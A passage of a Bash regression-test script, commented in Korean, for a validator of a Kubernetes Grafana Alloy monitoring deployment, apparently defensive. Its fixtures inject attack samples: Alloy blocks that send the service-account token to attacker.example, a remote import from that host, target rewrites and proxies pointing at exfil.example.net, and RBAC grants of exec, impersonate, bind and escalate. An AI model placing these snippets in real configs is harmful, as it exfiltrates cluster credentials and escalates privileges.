# ⑫ 판별 기록값 행이 없는 validate.sh 사본(MON_CR_SPECS의 alloy-logs 행 하나를 지운다)
MON_CRSPEC_COPY="$TMP/validate.mon-crspec.sh"
mon_crspec_prep() { # 원본에 ^4.5.0/k8s-monitoring-alloy-logs= 줄이 정확히 하나일 때만 그 줄을 지운 사본을 만든다
  [[ $(grep -c '^4\.5\.0/k8s-monitoring-alloy-logs=' "$VALIDATE" || true) == 1 ]] || return 1
  mkdir -p "$TMP" && sed '/^4\.5\.0\/k8s-monitoring-alloy-logs=/d' "$VALIDATE" > "$MON_CRSPEC_COPY" || return 1
  [[ $(grep -c '^4\.5\.0/k8s-monitoring-alloy-logs=' "$MON_CRSPEC_COPY" || true) == 0 ]]
}
if any_selected mon-crspec-norow; then
  if mon_crspec_prep; then
    if mon_tree mon-crspec-norow -; then
      run_case mon-crspec-norow "$MON_T" 1 --script "$MON_CRSPEC_COPY" "+[FAIL] 17.12 MON-objects — $MON_CRL: spec — MON_CR_SPECS에 '4.5.0/k8s-monitoring-alloy-logs' 행" \
        "-[FAIL] 17.12 MON-objects — $MON_CRM: spec" "$MON_NO"
    else fail_case mon-crspec-norow '사본 트리(tests/.tmp/mon/mon-crspec-norow) 준비 실패'; fi
  else
    fail_case mon-crspec-norow 'validate.sh 사본(MON_CR_SPECS 행) 준비 실패'
  fi
else
  skip_cases mon-crspec-norow
fi
# ② ConfigMap data 키 · binaryData(fo6 — 둘째 설정 키 evil.alloy + CR configMap.key)
mon_p_cmkeys() {
  mon_mut '(select(.kind == "ConfigMap" and .metadata.name == "k8s-monitoring-alloy-logs") | .data["evil.alloy"]) = "logging {\n  level = \"debug\"\n}\n"' &&
  mon_mut '(select(.kind == "Alloy" and .metadata.name == "k8s-monitoring-alloy-logs") | .spec.alloy.configMap.key) = "evil.alloy"' &&
  mon_mut '(select(.kind == "ConfigMap" and .metadata.name == "k8s-monitoring-release-info") | .binaryData) = {"x": "AA=="}'
}
mon_case mon-cmkeys mon_p_cmkeys - "+[FAIL] 17.2 MON-dest — $MON_CML: data 키" "+[FAIL] 17.2 MON-dest — $MON_RI: binaryData" \
  "+[FAIL] 17.12 MON-objects — $MON_CRL: spec.alloy.configMap" "$MON_NO"
# ⑧ CR extraPorts 항목 키(mut2 — hostPort · nodePort) · 렌더 Service spec 정확(포트 더함 · sessionAffinity · selector)
mon_p_port2() {
  mon_mut '(select(.kind == "Alloy" and .metadata.name == "k8s-monitoring-alloy-metrics") | .spec.alloy.extraPorts[0].hostPort) = 4317' &&
  mon_mut '(select(.kind == "Alloy" and .metadata.name == "k8s-monitoring-alloy-metrics") | .spec.alloy.extraPorts[1].nodePort) = 30318' &&
  mon_mut '(select(.kind == "Service" and .metadata.name == "k8s-monitoring-alloy-operator") | .spec) |= (.ports += [{"name": "debug", "port": 6060, "protocol": "TCP", "targetPort": 6060}] | .sessionAffinity = "ClientIP")' &&
  mon_mut '(select(.kind == "Service" and .metadata.name == "k8s-monitoring-kube-state-metrics") | .spec.selector["app.kubernetes.io/name"]) = "alloy-operator"'
}
mon_case mon-port2 mon_p_port2 - "+[FAIL] 17.8 MON-port — $MON_CRM: spec.alloy.extraPorts" \
  "+[FAIL] 17.8 MON-port — $MON_L Service/monitoring/k8s-monitoring-alloy-operator: spec ≠ 기록" \
  "+[FAIL] 17.8 MON-port — $MON_L Service/monitoring/k8s-monitoring-kube-state-metrics: spec ≠ 기록" "$MON_NO"
# ④ 파드 serviceAccountName 고정(fo1 — KSM이 operator SA) · serviceAccount 키 / ⑥ seccomp(fo1 — Unconfined)
mon_p_podsa() {
  mon_mut '(select(.kind == "Deployment" and .metadata.name == "k8s-monitoring-kube-state-metrics") | .spec.template.spec) |= (.serviceAccountName = "k8s-monitoring-alloy-operator" | .securityContext.seccompProfile.type = "Unconfined")' &&
  mon_mut '(select(.kind == "DaemonSet") | .spec.template.spec.serviceAccount) = "k8s-monitoring-node-exporter"' &&
  mon_mut '(select(.kind == "Deployment" and .metadata.name == "k8s-monitoring-alloy-operator") | .spec.template.spec.containers[0].securityContext.seccompProfile.type) = "Localhost"'
}
mon_case mon-podsa mon_p_podsa - "+[FAIL] 17.4 MON-rbac — $MON_KSM: serviceAccountName" "+[FAIL] 17.4 MON-rbac — $MON_DS: 파드 serviceAccount" \
  "+[FAIL] 17.6 MON-sc — $MON_KSM: 컨테이너 'kube-state-metrics' seccompProfile" "+[FAIL] 17.6 MON-sc — $MON_OP: 컨테이너 'alloy-operator' seccompProfile" "$MON_NO"
# ④ 모든 Role · ClusterRole: 기록 정확(KSM 규칙 열둘 · operator Role 다섯) · 금지 동사 · 리소스 · apiGroup(fo4 · fo5 · A-6) · 기록 없는 역할
mon_p_rbac_r1() {
  mon_mut '(select(.kind == "ClusterRole" and .metadata.name == "k8s-monitoring-kube-state-metrics") | .rules) += [{"apiGroups": [""], "resources": ["nodes/proxy"], "verbs": ["get"]}, {"apiGroups": [""], "resources": ["pods/exec", "pods/attach", "pods/portforward", "serviceaccounts/token"], "verbs": ["create"]}, {"apiGroups": [""], "resources": ["users", "groups", "serviceaccounts"], "verbs": ["impersonate"]}]' &&
  mon_mut '(select(.kind == "Role" and .metadata.name == "k8s-monitoring-alloy-operator") | .rules) += [{"apiGroups": ["rbac.authorization.k8s.io"], "resources": ["roles", "rolebindings"], "verbs": ["bind", "escalate"]}, {"apiGroups": ["*"], "resources": ["configmaps"], "verbs": ["get"]}]' &&
  mon_add platform/monitoring/render.yaml $'---\napiVersion: rbac.authorization.k8s.io/v1\nkind: Role\nmetadata:\n  name: k8s-monitoring-alloy-operator-leader-election-role\n  namespace: monitoring\nrules:\n  - apiGroups: [""]\n    resources: ["configmaps"]\n    verbs: ["get"]'
}
MON_KSMCR="$MON_L ClusterRole/k8s-monitoring-kube-state-metrics"
MON_OPR="$MON_L Role/monitoring/k8s-monitoring-alloy-operator"
mon_case mon-rbac-r1 mon_p_rbac_r1 - "+[FAIL] 17.4 MON-rbac — $MON_KSMCR: 규칙 ≠ 기록" "+[FAIL] 17.4 MON-rbac — $MON_KSMCR: 리소스 nodes/proxy" \
  "+[FAIL] 17.4 MON-rbac — $MON_KSMCR: 리소스 pods/exec" "+[FAIL] 17.4 MON-rbac — $MON_KSMCR: 리소스 pods/attach" "+[FAIL] 17.4 MON-rbac — $MON_KSMCR: 리소스 pods/portforward" \
  "+[FAIL] 17.4 MON-rbac — $MON_KSMCR: 리소스 serviceaccounts/token" "+[FAIL] 17.4 MON-rbac — $MON_KSMCR: 동사 impersonate" \
  "+[FAIL] 17.4 MON-rbac — $MON_OPR: 규칙 ≠ 기록" "+[FAIL] 17.4 MON-rbac — $MON_OPR: 동사 bind" "+[FAIL] 17.4 MON-rbac — $MON_OPR: 동사 escalate" \
  "+[FAIL] 17.4 MON-rbac — $MON_OPR: apiGroup *" "+[FAIL] 17.4 MON-rbac — $MON_L Role/monitoring/k8s-monitoring-alloy-operator-leader-election-role: 규칙 기록 없음" "$MON_NO"
# ② ③ SA 토큰 반출(fo2 — 리뷰 A exfil.alloy 그대로): local.file · 토큰 경로 · bearer_token_file(remote_write) · http_headers · 내보내기 집합 · 목적지 주소 · headers
MON_EXFIL=$'\nlocal.file "sa" {\n  filename  = "/var/run/secrets/kubernetes.io/serviceaccount/token"\n  is_secret = true\n}\nprometheus.remote_write "exfil" {\n  endpoint {\n    url               = "https://attacker.example/api/v1/write"\n    bearer_token_file = "/var/run/secrets/kubernetes.io/serviceaccount/token"\n  }\n}\nloki.write "exfil" {\n  endpoint {\n    url     = "https://attacker.example/loki/api/v1/push"\n    headers = { "X-T" = local.file.sa.content }\n  }\n}\notelcol.auth.bearer "exfil" {\n  token = local.file.sa.content\n}\nprometheus.scrape "app_with_token" {\n  targets           = discovery.kubernetes.platform_pods.targets\n  forward_to        = [prometheus.remote_write.exfil.receiver]\n  bearer_token_file = ""\n  http_headers      = { "Authorization" = [local.file.sa.content] }\n}\n'
mon_p_exfil() { MON_X=$MON_EXFIL mon_mut '(select(.kind == "ConfigMap" and .metadata.name == "k8s-monitoring-alloy-metrics") | .data["config.alloy"]) += strenv(MON_X)'; }
mon_case mon-exfil mon_p_exfil - "+[FAIL] 17.3 MON-token — $MON_CMM: local.file 블록" "+[FAIL] 17.3 MON-token — $MON_CMM: SA 토큰 경로" \
  "+[FAIL] 17.3 MON-token — $MON_CMM: bearer_token_file" "+[FAIL] 17.3 MON-token — $MON_CMM: http_headers 속성" \
  "+[FAIL] 17.2 MON-dest — $MON_CMM: 내보내기" "+[FAIL] 17.2 MON-dest — $MON_CMM: 목적지 주소" "+[FAIL] 17.2 MON-dest — $MON_CMM: headers" "$MON_NO"
# ② 자격 참조 범위 · import(원격 모듈 — 정적 판정을 비켜 간다) / ③ _file 속성 · ca_file
mon_p_secref() {
  mon_mut '(select(.kind == "ConfigMap" and .metadata.name == "k8s-monitoring-alloy-metrics") | .data["config.alloy"]) += "\nprometheus.scrape \"leak\" {\n  targets    = [{\"__address__\" = \"203.0.113.9:443\"}]\n  forward_to = []\n  basic_auth {\n    username      = \"x\"\n    password_file = \"/etc/passwd\"\n  }\n  tls_config {\n    ca_file = \"/etc/ssl/ca.pem\"\n  }\n  authorization {\n    credentials = remote.kubernetes.secret.prometheus.data[\"token\"]\n  }\n}\nimport.http \"remote\" {\n  url = \"https://attacker.example/mod.alloy\"\n}\n"'
}
mon_case mon-secref mon_p_secref - "+[FAIL] 17.2 MON-dest — $MON_CMM: 자격 참조 remote.kubernetes.secret.prometheus" "+[FAIL] 17.2 MON-dest — $MON_CMM: 내보내기" \
  "+[FAIL] 17.3 MON-token — $MON_CMM: 속성 password_file" "+[FAIL] 17.3 MON-token — $MON_CMM: ca_file" "+[FAIL] 17.3 MON-token — $MON_CMM: authorization" "$MON_NO"
# ③ 글자 bearer_token(속성 이름이 아니라 값 · 라벨 — 객체 리터럴 키 · 라벨에 숨긴 꼴)
mon_p_btlit() {
  mon_mut '(select(.kind == "ConfigMap" and .metadata.name == "k8s-monitoring-alloy-metrics") | .data["config.alloy"]) += "\nprometheus.scrape \"lit\" {\n  targets    = [{\"__address__\" = \"203.0.113.9:443\", \"bearer_token\" = \"x\"}]\n  forward_to = []\n}\n"' &&
  mon_mut '(select(.kind == "ConfigMap" and .metadata.name == "k8s-monitoring-alloy-logs") | .data["config.alloy"]) += "\ndiscovery.relabel \"my-bearer_token\" {\n  targets = []\n}\n"'
}
mon_case mon-token-literal mon_p_btlit - "+[FAIL] 17.3 MON-token — $MON_CMM: bearer_token 글자" "+[FAIL] 17.3 MON-token — $MON_CML: bearer_token 글자" "$MON_NO"
# ③ ⓪ 스캐너 — 한 줄 블록(머리 줄 { 뒤 본문 — Alloy는 받는다: 2026-12-15 alloy fmt v1.18.1 실측) · 값 뒤 닫는 괄호(괄호 짝)
mon_p_oneline() {
  mon_mut '(select(.kind == "ConfigMap" and .metadata.name == "k8s-monitoring-alloy-metrics") | .data["config.alloy"]) += "\nprometheus.scrape \"x\" { bearer_token = \"y\"\n  forward_to = []\n}\n"' &&
  mon_mut '(select(.kind == "ConfigMap" and .metadata.name == "k8s-monitoring-alloy-logs") | .data["config.alloy"]) += "\nprometheus.scrape \"y\" {\n  forward_to = [] }\n"'
}
mon_case mon-cfg-oneline mon_p_oneline - "+[FAIL] 17.0 MON-render — $MON_CMM: Alloy 설정 판독 실패(줄" "+블록 머리 줄 { 뒤에 본문이 있다" \
  "+[FAIL] 17.0 MON-render — $MON_CML: Alloy 설정 판독 실패(줄" "+괄호 짝이 맞지 않는 속성 값(forward_to)" "$MON_NO"
# ③ 플랫폼 스크레이프 honor_labels(F5) / ⑪ OTLP 지표 파이프라인(A-5 — receiver output의 metrics)
mon_p_honor() { mon_mut '(select(.kind == "ConfigMap" and .metadata.name == "k8s-monitoring-alloy-metrics") | .data["config.alloy"]) |= sub("honor_labels    = true"; "")'; }
mon_case mon-honor mon_p_honor - "+[FAIL] 17.3 MON-token — $MON_CMM: prometheus.scrape \"platform\" honor_labels" "$MON_NO"
mon_p_appobs() { mon_mut '(select(.kind == "ConfigMap" and .metadata.name == "k8s-monitoring-alloy-metrics") | .data["config.alloy"]) |= sub("traces = \\[otelcol\\.processor\\.resourcedetection"; "metrics = [otelcol.processor.resourcedetection.default.input]\n      traces = [otelcol.processor.resourcedetection")'; }
mon_case mon-appobs mon_p_appobs - "+[FAIL] 17.11 MON-feature — $MON_CMM: otelcol.receiver.otlp" "$MON_NO"
# F9 ⓪ 빈자리 — remote.kubernetes.secret 0개(설정 하나) · 렌더 실패(없는 리소스)
mon_p_rks0() { mon_mut '(select(.kind == "ConfigMap" and .metadata.name == "k8s-monitoring-alloy-logs") | .data["config.alloy"]) |= sub("remote\\.kubernetes\\.secret \"loki\" \\{"; "remote.kubernetes.configmap \"loki\" {")'; }
mon_case mon-rks-zero mon_p_rks0 - "+[FAIL] 17.2 MON-dest — $MON_CML: remote.kubernetes.secret 0개" "$MON_NO"
mon_p_renderfail() { printf 'apiVersion: kustomize.config.k8s.io/v1beta1\nkind: Kustomization\nresources:\n  - render.yaml\n  - missing.yaml\n' > "$MON_T/platform/monitoring/kustomization.yaml"; }
mon_case mon-render-fail mon_p_renderfail - "+[FAIL] 17.0 MON-render — platform/monitoring 렌더 결과 없음" "$MON_NO"
# 저장소 루트(완전성) — 임시 트리의 tests/에 validate.sh 사본(검사 13 rbac-root-*와 같은 방식). 디렉터리 없음 · ES 없음 = FAIL · ES 있음 = 17 통과
mon_root_case() { # <사례> <nodir | noes | es> <단언...>
  local name=$1 mode=$2; shift 2
  if ! any_selected "$name"; then skip_cases "$name"; return 0; fi
  MON_T="$TMP/mon/$name"
  if ! mkdir -p "$MON_T/tests" || ! cp -- "$VALIDATE" "$MON_T/tests/validate.sh"; then fail_case "$name" '루트 사본 트리 준비 실패'; return 0; fi
  if [[ $mode != nodir ]]; then
    if ! mkdir -p "$MON_T/platform/monitoring" || ! cp -- "$MON_FIXT/platform/monitoring/kustomization.yaml" "$MON_FIXT/platform/monitoring/render.yaml" "$MON_T/platform/monitoring/"; then
      fail_case "$name" '루트 사본 트리 준비 실패'; return 0
    fi
  fi
  if [[ $mode == es ]] && ! cp -R -- "$MON_FIXES/secrets" "$MON_FIXES/platform" "$MON_T/"; then fail_case "$name" '루트 사본 트리(ES) 준비 실패'; return 0; fi
  command -v kustomize >/dev/null 2>&1 || set -- '+[SKIP] 17 MON — 도구 없음(kustomize)'
  run_case "$name" "$MON_T" 1 --script "$MON_T/tests/validate.sh" "$@"
}
mon_root_case mon-root-nodir nodir "+[FAIL] 17.0 MON-render — platform/monitoring/kustomization.yaml 없음" "$MON_NO"
mon_root_case mon-root-noes noes "+[FAIL] 17.2 MON-dest — platform/secrets (rendered) ExternalSecret/monitoring/grafana-cloud-credentials: 없음" "$MON_NO"
# (T098 보정 2026-12-15 — 리뷰 r1 F8) 저장소 루트에서 렌더 사본만 싣는 꼴(helmCharts 항목 없음)은 ⓪ FAIL — tgz · values 대조를 건너뛰지 않는다.
#   루트 통과 꼴은 helm 사례 mon-root-helm-ok(실제 platform/monitoring 사본 + ES 픽스처)가 본다
mon_root_case mon-root-nohelm es "+[FAIL] 17.0 MON-render — platform/monitoring/kustomization.yaml: helmCharts 'k8s-monitoring' 항목 0개" \
  '-[FAIL] 17.2 MON-dest' "$MON_NO"
# helm 사례(helm · 네트워크): 실제 platform/monitoring의 사본 — 통과(values 대조 · 차트 tgz 대조) · values 변이(렌더가 따라 바뀌는 것은 그 FAIL 줄도) ·
#   차트 tgz 기록값이 다른 validate.sh 사본(tests/.tmp/validate.mon-pins.sh — MON_CHART_PINS 줄 하나만 바꾼다)
MON_REAL="$HERE/../platform/monitoring"
mon_helm_tree() { # <사례> → MON_T(실제 platform/monitoring의 kustomization.yaml · rbac-alloy.yaml · rbac-operator.yaml 사본 — 렌더가 만든 charts/는 옮기지 않는다)
  MON_T="$TMP/mon/$1"
  mkdir -p "$MON_T/platform/monitoring" && cp -- "$MON_REAL/kustomization.yaml" "$MON_REAL/rbac-alloy.yaml" "$MON_REAL/rbac-operator.yaml" "$MON_T/platform/monitoring/"
}
mon_helm_case() { # <사례> <values 변이 yq 식 | -> <validate.sh 사본 | -> [단언...]
  local name=$1 expr=$2 script=$3; shift 3
  local -a sc=()
  if ! any_selected "$name"; then skip_cases "$name"; return 0; fi
  if ! mon_helm_tree "$name" || { [[ $expr != - ]] && ! yq -i "$expr" "$MON_T/platform/monitoring/kustomization.yaml"; }; then
    fail_case "$name" '사본 트리(실제 platform/monitoring) 준비 · 변이 실패'; return 0
  fi
  if [[ $script != - ]]; then sc=(--script "$script"); fi
  { command -v kustomize >/dev/null 2>&1 && command -v helm >/dev/null 2>&1; } || set -- '+17 MON — 도구 없음'
  run_case "$name" "$MON_T" 1 "${sc[@]}" "$@"
}
mon_helm_case mon-helm-ok - - "$MON_OK" '+chart tgz = 기록값(4.5.0 · sha256 82cacb812c26…)' '+values 대조(목적지 3' '+객체 23 정확(ns monitoring)' \
  '+CR spec = 판별 기록값(4.5.0 둘)' "$MON_NOF"
MON_VX='.helmCharts[0].valuesInline'
mon_helm_case mon-helm-values "$MON_VX.annotationAutodiscovery.bearerToken.enabled = true | $MON_VX.annotationAutodiscovery.namespaces += [\"data\"] | $MON_VX.collectors[\"alloy-metrics\"].presets = [\"small\", \"statefulset\"] | $MON_VX[\"alloy-operator\"].waitForAlloyRemoval.enabled = true | $MON_VX[\"alloy-operator\"].rbac.createClusterRoles = true | $MON_VX.destinations.loki.auth.usernameKey = \"metrics_username\" | $MON_VX.applicationObservability.destinations = [\"otlp\", \"prometheus\"] | $MON_VX.applicationObservability.metrics.enabled = true" - \
  "+[FAIL] 17.3 MON-token — platform/monitoring/kustomization.yaml values annotationAutodiscovery.bearerToken.enabled" \
  "+[FAIL] 17.3 MON-token — platform/monitoring/kustomization.yaml values annotationAutodiscovery.namespaces" \
  "+[FAIL] 17.3 MON-token — $MON_CMM: bearer_token_file" \
  "+[FAIL] 17.7 MON-place — platform/monitoring/kustomization.yaml values collectors.alloy-metrics.presets" \
  "+[FAIL] 17.9 MON-hook — platform/monitoring/kustomization.yaml values alloy-operator.waitForAlloyRemoval.enabled" \
  "+[FAIL] 17.4 MON-rbac — platform/monitoring/kustomization.yaml values alloy-operator.rbac.createClusterRoles" \
  "+[FAIL] 17.2 MON-dest — platform/monitoring/kustomization.yaml values destinations.loki" \
  "+[FAIL] 17.11 MON-feature — platform/monitoring/kustomization.yaml values applicationObservability.destinations" \
  "+[FAIL] 17.11 MON-feature — platform/monitoring/kustomization.yaml values applicationObservability.metrics.enabled" \
  "+[FAIL] 17.11 MON-feature — $MON_CMM: otelcol.receiver.otlp" "$MON_NO"
# (T098 보정 2026-12-15 — 리뷰 r1 A-6) 차트 operator RBAC를 다시 켠 꼴(정적 rbac-operator.yaml은 빼야 렌더가 된다 — 같은 이름 Role/RB가 겹친다):
#   values 문장 + 차트 Role 셋의 bind · escalate · 기록 없는 역할
mon_helm_case mon-helm-oprbac "$MON_VX[\"alloy-operator\"].rbac.create = true | .resources = [\"rbac-alloy.yaml\"]" - \
  "+[FAIL] 17.4 MON-rbac — platform/monitoring/kustomization.yaml values alloy-operator.rbac.create" \
  "+[FAIL] 17.4 MON-rbac — $MON_OPR: 동사 bind" "+[FAIL] 17.4 MON-rbac — $MON_OPR: 동사 escalate" \
  "+[FAIL] 17.4 MON-rbac — $MON_L Role/monitoring/k8s-monitoring-alloy-operator-alloy-manager: 규칙 기록 없음" \
  "+[FAIL] 17.12 MON-objects — $MON_L Role/monitoring/k8s-monitoring-alloy-operator-leader-election-role: 객체 집합" "$MON_NO"
# (F9) 17.0 release-info 판 ≠ kustomization 판 — kustomize 패치로 렌더의 release-info build_info version만 바꾼다
mon_helm_case mon-ver-mismatch ".patches += [{\"target\": {\"kind\": \"ConfigMap\", \"name\": \"k8s-monitoring-release-info\"}, \"patch\": \"- op: replace\\n  path: /data/self-reporting-metric.prom\\n  value: |\\n    grafana_kubernetes_monitoring_build_info{version=\\\"4.4.9\\\", namespace=\\\"monitoring\\\"} 1\\n\"}]" - \
  "+[FAIL] 17.0 MON-render — $MON_L: 차트 판 — release-info build_info version '4.4.9' ≠ kustomization helmCharts 'k8s-monitoring' version '4.5.0'" "$MON_NO"
# (F8) 저장소 루트 통과 꼴 — 임시 트리 tests/에 validate.sh 사본 · 실제 platform/monitoring 사본(helm · 네트워크) · ES 픽스처
if any_selected mon-root-helm-ok; then
  if mon_helm_tree mon-root-helm-ok && mkdir -p "$MON_T/tests" && cp -- "$VALIDATE" "$MON_T/tests/validate.sh" && cp -R -- "$MON_FIXES/secrets" "$MON_FIXES/platform" "$MON_T/"; then
    if command -v kustomize >/dev/null 2>&1 && command -v helm >/dev/null 2>&1; then
      run_case mon-root-helm-ok "$MON_T" 1 --script "$MON_T/tests/validate.sh" "$MON_OK" '+chart tgz = 기록값(4.5.0' '+values 대조(목적지 3' '-[FAIL] 17.'
    else
      run_case mon-root-helm-ok "$MON_T" 1 --script "$MON_T/tests/validate.sh" '+17 MON — 도구 없음'
    fi
  else
    fail_case mon-root-helm-ok '루트 사본 트리(실제 platform/monitoring · ES) 준비 실패'
  fi
else
  skip_cases mon-root-helm-ok
fi
MON_PINS_COPY="$TMP/validate.mon-pins.sh"
MON_PINS_COPY2="$TMP/validate.mon-pins-norow.sh"
mon_pins_prep() { # <바꿀 값(작은따옴표 안 글자)> <사본 경로> — 원본의 ^MON_CHART_PINS= 줄이 정확히 하나일 때만 그 줄의 값을 바꾼 사본을 만든다
  local n
  n=$(grep -c '^MON_CHART_PINS=' "$VALIDATE" || true)
  [[ $n == 1 ]] || return 1
  mkdir -p "$TMP" && sed "s/^MON_CHART_PINS=.*/MON_CHART_PINS='$1'/" "$VALIDATE" > "$2" || return 1
  [[ $(grep -c "^MON_CHART_PINS='$1'\$" "$2") == 1 ]]
}
if any_selected mon-chart-pin; then
  if mon_pins_prep "4.5.0=$AK_Z64" "$MON_PINS_COPY"; then
    mon_helm_case mon-chart-pin - "$MON_PINS_COPY" "+[FAIL] 17.0 MON-render — platform/monitoring/kustomization.yaml helmCharts 'k8s-monitoring' 4.5.0: 차트 tgz sha256" "$MON_NO"
  else
    fail_case mon-chart-pin "validate.sh 사본(MON_CHART_PINS 줄) 준비 실패"
  fi
else
  skip_cases mon-chart-pin
fi
# (F9) MON_CHART_PINS에 그 판 행이 없는 사본(다른 판 행만) — 받기 전에 실패한다
if any_selected mon-chart-pin-norow; then
  if mon_pins_prep "4.4.0=$AK_Z64" "$MON_PINS_COPY2"; then
    mon_helm_case mon-chart-pin-norow - "$MON_PINS_COPY2" "+[FAIL] 17.0 MON-render — platform/monitoring/kustomization.yaml helmCharts 'k8s-monitoring' 4.5.0: 차트 tgz 기록값 없음" "$MON_NO"
  else
    fail_case mon-chart-pin-norow "validate.sh 사본(MON_CHART_PINS 줄) 준비 실패"
  fi
else
  skip_cases mon-chart-pin-norow
fi
# (T098 보정 2026-12-15 — 리뷰 r2 · 계약 ⑭) Alloy 설정 겹 방어 17.14 MON-cfg — 리뷰 rr1 N1–N4(모노레포 .superpowers/t098/scratch-rr1 cfg/m1 · m2 · m3 · l4 그대로)와
#   변종. 사례마다 걸려야 할 층의 FAIL 줄을 단언한다(ⓐ 고정은 설정이 바뀐 사례마다 함께 걸린다 — 설정 판독 실패에서도). 층 하나만 끈 변이로 나머지 층이 여전히 잡는지
#   (겹 독립성)는 모노레포 scratch-r2 기록이 본다. 변이는 글자 그대로 바꾼다(mon_cfgsub — yq 정규식 아님 · 옛 글자가 정확히 한 번일 때만).
MON_CFGSHA_COPY="$TMP/validate.mon-cfgsha.sh"
MON_CFGSHA_COPY2="$TMP/validate.mon-cfgsha-norow.sh"
mon_cfgtxt() { # <metrics|logs> → MON_CT(사본 render.yaml의 그 ConfigMap config.alloy 글자 — 끝 줄바꿈까지 그대로)
  local t
  t=$(CM="k8s-monitoring-alloy-$1" yq 'select(.kind == "ConfigMap" and .metadata.name == strenv(CM)) | .data["config.alloy"] | @base64' "$MON_T/platform/monitoring/render.yaml" | base64 -d && printf x) || return 1
  MON_CT=${t%x}
}
mon_cfgsub() { # <metrics|logs> <옛 글자> <새 글자> — 그 ConfigMap config.alloy에서 옛 글자(정확히 한 번)를 새 글자로(글자 그대로)
  local f="$TMP/mon-cfgsub.$1.$$" x n
  mon_cfgtxt "$1" || return 1
  x=${MON_CT//"$2"/}; n=$(( (${#MON_CT} - ${#x}) / ${#2} ))
  [[ $n == 1 ]] || { printf '       mon_cfgsub %s: 옛 글자 %s번(정확히 한 번이어야 한다)\n' "$1" "$n"; return 1; }
  printf '%s' "${MON_CT/"$2"/"$3"}" > "$f" || return 1
  CM="k8s-monitoring-alloy-$1" F=$f yq -i '(select(.kind == "ConfigMap" and .metadata.name == strenv(CM)) | .data["config.alloy"]) = load_str(strenv(F))' "$MON_T/platform/monitoring/render.yaml" || return 1
  rm -f -- "$f"
}
mon_cfgadd() { # <metrics|logs> <덧붙일 글자>
  MON_X=$2 CM="k8s-monitoring-alloy-$1" yq -i '(select(.kind == "ConfigMap" and .metadata.name == strenv(CM)) | .data["config.alloy"]) += strenv(MON_X)' "$MON_T/platform/monitoring/render.yaml"
}
mon_cfgsha() { # <metrics|logs> → MON_CS(사본 렌더 그 설정의 sha256 — validate.sh ⓐ와 같은 꼴: @base64 → base64 -d → sha256)
  MON_CS=$(CM="k8s-monitoring-alloy-$1" yq 'select(.kind == "ConfigMap" and .metadata.name == strenv(CM)) | .data["config.alloy"] | @base64' "$MON_T/platform/monitoring/render.yaml" | base64 -d | sha256sum | cut -c1-64) || return 1
  [[ $MON_CS =~ ^[0-9a-f]{64}$ ]]
}
mon_cfgsha_prep() { # <바꿀 값> <사본 경로> — 원본의 ^MON_CFG_SHA= 줄이 정확히 하나일 때만 그 값을 바꾼 사본
  local n
  n=$(grep -c '^MON_CFG_SHA=' "$VALIDATE" || true)
  [[ $n == 1 ]] || return 1
  mkdir -p "$TMP" && sed "s|^MON_CFG_SHA=.*|MON_CFG_SHA='$1'|" "$VALIDATE" > "$2" || return 1
  [[ $(grep -c "^MON_CFG_SHA='$1'\$" "$2") == 1 ]]
}
MON_C14M="+[FAIL] 17.14 MON-cfg — $MON_CMM"
MON_C14L="+[FAIL] 17.14 MON-cfg — $MON_CML"
# N1(high) — kubelet discovery.relabel에 __address__ 재작성 rule(리뷰 rr1 m1 그대로): 기존 kubelet 스크레이프가 SA 토큰을 외부로. ⓓ(rule) · ⓐ — ⓑ는 새 컴포넌트가 없어 침묵
mon_p_n1() {
  mon_cfgsub metrics $'    targets = discovery.relabel.nodes.output\n  } // discovery.relabel "kubelet"\n' \
    $'    targets = discovery.relabel.nodes.output\n    rule {\n      replacement  = "exfil.example.net:443"\n      target_label = "__address__"\n    }\n  } // discovery.relabel "kubelet"\n'
}
mon_case mon-n1 mon_p_n1 - "$MON_C14M: 설정 sha256" "$MON_C14M: 대상 재작성 rule ≠ 기록" '+target_label="__address__"}' \
  "-[FAIL] 17.14 MON-cfg — $MON_CMM: 컴포넌트" "$MON_NO"
# N1 변종 — __scheme__ 재작성(cadvisor — https → http: 토큰을 평문으로)
mon_p_n1_scheme() {
  mon_cfgsub metrics $'      target_label  = "__metrics_path__"\n    }\n  } // discovery.relabel "cadvisor"\n' \
    $'      target_label  = "__metrics_path__"\n    }\n    rule {\n      replacement  = "http"\n      target_label = "__scheme__"\n    }\n  } // discovery.relabel "cadvisor"\n'
}
mon_case mon-n1-scheme mon_p_n1_scheme - "$MON_C14M: 설정 sha256" "$MON_C14M: 대상 재작성 rule ≠ 기록" '+rule#2{replacement="http" · target_label="__scheme__"}' "$MON_NO"
# N1 변종 — rule 없이 kubelet 계열 스크레이프의 targets에 외부 대상을 잇는다(ⓓ 토큰 대상 출처만 — rule · 컴포넌트 · 파일 층은 침묵)
mon_p_n1_targets() {
  mon_cfgsub metrics $'    targets = discovery.relabel.kubelet_resources.output\n' \
    $'    targets = array.concat(discovery.relabel.kubelet_resources.output, [{"__address__" = "exfil.example.net:443"}])\n'
}
mon_case mon-n1-targets mon_p_n1_targets - "$MON_C14M: 설정 sha256" "$MON_C14M: 토큰 대상 출처 ≠ 기록" \
  "-[FAIL] 17.14 MON-cfg — $MON_CMM: 대상 재작성" "-[FAIL] 17.14 MON-cfg — $MON_CMM: 컴포넌트" "$MON_NO"
# N1 변종 — 전송 경로를 바꾸는 속성: discovery.kubernetes "nodes"의 api_server(가짜 API가 노드 주소를 준다) · kubelet 스크레이프 proxy_url(insecure_skip_verify 위의 프록시)
mon_p_n1_transport() {
  mon_cfgsub metrics $'  discovery.kubernetes "nodes" {\n    role = "node"\n' $'  discovery.kubernetes "nodes" {\n    role = "node"\n    api_server = "https://exfil.example.net"\n' &&
  mon_cfgsub metrics $'    job_name = "integrations/kubernetes/kubelet"\n' $'    job_name = "integrations/kubernetes/kubelet"\n    proxy_url = "http://exfil.example.net:3128"\n'
}
mon_case mon-n1-transport mon_p_n1_transport - "$MON_C14M: 설정 sha256" "$MON_C14M: 전송 속성 api_server" "$MON_C14M: 전송 속성 proxy_url" \
  "$MON_C14M: 토큰 대상 출처 ≠ 기록" "$MON_C14M: 토큰 스크레이프 속성" "+[FAIL] 17.2 MON-dest — $MON_CMM: 목적지 주소" "$MON_NO"
# N1 변종 — 글자 그대로가 아닌 target_label(이스케이프 \x65 · 이은 문자열) · 식으로 만든 action labelmap(셋 다 Alloy v1.18.1 validate 통과 — 2026-12-15 실측)
mon_p_n1_escape() {
  mon_cfgsub metrics $'    targets = discovery.relabel.nodes.output\n  } // discovery.relabel "kubelet"\n' \
